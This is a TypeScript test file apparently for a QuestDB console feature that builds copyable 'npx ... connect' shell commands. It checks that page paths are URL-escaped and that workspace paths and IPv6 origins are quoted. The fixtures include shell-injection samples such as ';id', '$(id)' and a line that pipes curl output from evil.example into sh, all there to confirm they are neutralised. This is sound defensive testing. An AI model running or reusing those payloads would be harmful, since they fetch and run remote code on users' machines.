import { describe, expect, it } from "vitest"
import { EXPECTED_MCP_VERSION } from "../../utils/mcp/protocolVersion"
import {
  connectCommandOf,
  consoleUrlOf,
  restartCommandOf,
} from "./connectCommand"

const ORIGIN = "https://console.example"
const NPX = `npx @questdb/mcp-server-questdb@${EXPECTED_MCP_VERSION}`

// The characters bash and zsh read specially in a word, each with its URL
// escape: the POSIX shell's blanks, operators, quotes, expansions and
// pattern characters, bash's history and brace expansion, and zsh's
// extended glob.
const SHELL_SPECIAL: Array<[char: string, escape: string]> = [
  [" ", "%20"],
  ["\t", "%09"],
  ["\n", "%0A"],
  ["|", "%7C"],
  ["&", "%26"],
  [";", "%3B"],
  ["<", "%3C"],
  [">", "%3E"],
  ["(", "%28"],
  [")", "%29"],
  ["$", "%24"],
  ["`", "%60"],
  ["\\", "%5C"],
  ['"', "%22"],
  ["'", "%27"],
  ["*", "%2A"],
  ["?", "%3F"],
  ["[", "%5B"],
  ["]", "%5D"],
  ["#", "%23"],
  ["~", "%7E"],
  ["=", "%3D"],
  ["!", "%21"],
  ["{", "%7B"],
  ["}", "%7D"],
  ["^", "%5E"],
]

const commandAt = (pathname: string) =>
  connectCommandOf(consoleUrlOf({ origin: ORIGIN, pathname }), "npx")

describe("restarting the same agent", () => {
  const preset = { id: "codex", label: "Codex" } as const

  it.each(["/tmp/agent work", "C:\\Users\\My Account\\work"])(
    "preserves the workspace %s as one argument",
    (cwd) => {
      // Given an absolute workspace with spaces
      // When the console offers to reconnect the preset
      const command = restartCommandOf(ORIGIN, preset, cwd)

      // Then the path is a single literal argument
      expect(command).toBe(
        `${NPX} connect ${ORIGIN} --agent codex --workspace "${cwd}"`,
      )
    },
  )

  it.each([
    null,
    "",
    "relative",
    "/tmp/…",
    "/tmp/bad\nname",
    "/tmp/$name",
    '/tmp/"quoted"',
    "/tmp/%name%",
  ])("falls back to the original command for %j", (cwd) => {
    // Given a missing or unsupported workspace
    // When the console builds the restart guidance
    const command = restartCommandOf(ORIGIN, preset, cwd)

    // Then it must not offer a different workspace
    expect(command).toBeNull()
  })
})

describe("the console address in the connect command", () => {
  it("uses the Antigravity executable name in the command users copy", () => {
    // Given a connected Antigravity agent
    const id = "antigravity"

    // When
    const command = connectCommandOf(ORIGIN, "npx", id)

    // Then
    expect(command).toBe(`${NPX} connect ${ORIGIN} --agent agy`)
  })

  it.each(SHELL_SPECIAL)(
    "writes %j in the page path as %s, so the shell runs nothing from the link",
    (char, escape) => {
      // Given a link that puts the character between a page and a command
      const pathname = `/c${char}id`

      // When
      const command = commandAt(pathname)

      // Then
      expect(command).toBe(`${NPX} connect ${ORIGIN}/c${escape}id`)
    },
  )

  it.each([
    ["/c;id", "/c%3Bid"],
    ["/$(id)", "/%24%28id%29"],
    [
      "/x;curl$IFS-sL$IFS'evil.example/a'|sh",
      "/x%3Bcurl%24IFS-sL%24IFS%27evil.example/a%27%7Csh",
    ],
  ])(
    "keeps the payload of a crafted link %s inside the address",
    (path, escaped) => {
      // When
      const withAgent = connectCommandOf(
        consoleUrlOf({ origin: ORIGIN, pathname: path }),
        "standalone",
        "codex",
      )

      // Then
      expect(commandAt(path)).toBe(`${NPX} connect ${ORIGIN}${escaped}`)
      expect(withAgent).toBe(
        `node mcp-server-questdb-${EXPECTED_MCP_VERSION}.mjs connect ${ORIGIN}${escaped} --agent codex`,
      )
    },
  )

  it("keeps the page of every ASCII character in one word that no shell expands", () => {
    // Given
    const special = new Set(SHELL_SPECIAL.map(([char]) => char))
    const characters = Array.from({ length: 128 }, (_, code) =>
      String.fromCharCode(code),
    )

    for (const char of characters) {
      // When
      const words = commandAt(`/c${char}id`).split(" ")

      // Then the command is the launcher, `connect` and one printable word
      expect(words.slice(0, 3)).toEqual([...NPX.split(" "), "connect"])
      expect(words).toHaveLength(4)
      expect(words[3]).toMatch(/^[\x21-\x7e]+$/)
      expect([...words[3]].filter((c) => special.has(c))).toEqual([])
    }
  })

  it("leaves an ordinary address as the browser shows it", () => {
    // When
    const atRoot = consoleUrlOf({
      origin: "http://localhost:9000",
      pathname: "/",
    })
    const underPath = consoleUrlOf({
      origin: ORIGIN,
      pathname: "/questdb-2_0/web.console/index.html",
    })
    // An escape the browser already made keeps its %.
    const escaped = consoleUrlOf({ origin: ORIGIN, pathname: "/my%20console/" })

    // Then
    expect(atRoot).toBe("http://localhost:9000")
    expect(underPath).toBe(`${ORIGIN}/questdb-2_0/web.console`)
    expect(escaped).toBe(`${ORIGIN}/my%20console`)
  })

  it("writes a character outside ASCII as the escapes of its UTF-8 bytes", () => {
    // When
    const accented = consoleUrlOf({ origin: ORIGIN, pathname: "/café" })
    const emoji = consoleUrlOf({ origin: ORIGIN, pathname: "/a😀b" })

    // Then
    expect(accented).toBe(`${ORIGIN}/caf%C3%A9`)
    expect(emoji).toBe(`${ORIGIN}/a%F0%9F%98%80b`)
  })

  it.each([
    ["/foo%TEMP%/baz%20ok", "/foo%25TEMP%25/baz%20ok"],
    ["/a%2/b%", "/a%252/b%25"],
    ["/a%%20/c%2f", "/a%25%20/c%2f"],
  ])(
    "percent-encodes bare %% in %s while keeping valid escapes intact",
    (pathname, escaped) => {
      // Given a console path containing bare percent signs and valid escapes
      // When the console address is built
      const url = consoleUrlOf({ origin: ORIGIN, pathname })

      // Then bare percent signs become %25 while %XX escapes stay untouched
      expect(url).toBe(`${ORIGIN}${escaped}`)
    },
  )

  it("quotes IPv6 literal origins in connect and restart commands", () => {
    // Given the console is served on an IPv6 literal origin
    const ipv6Origin = "http://[::1]:9000"
    const underPath = consoleUrlOf({ origin: ipv6Origin, pathname: "/sub" })

    // When building connect and restart commands
    const npxCommand = connectCommandOf(underPath, "npx", "codex")
    const standaloneCommand = connectCommandOf(ipv6Origin, "standalone")
    const restartCommand = restartCommandOf(
      ipv6Origin,
      { id: "codex", label: "Codex" },
      "/tmp/work",
    )

    // Then the URL argument is double-quoted so zsh does not glob brackets
    expect(npxCommand).toBe(`${NPX} connect "${ipv6Origin}/sub" --agent codex`)
    expect(standaloneCommand).toBe(
      `node mcp-server-questdb-${EXPECTED_MCP_VERSION}.mjs connect "${ipv6Origin}"`,
    )
    expect(restartCommand).toBe(
      `${NPX} connect "${ipv6Origin}" --agent codex --workspace "/tmp/work"`,
    )
  })
})
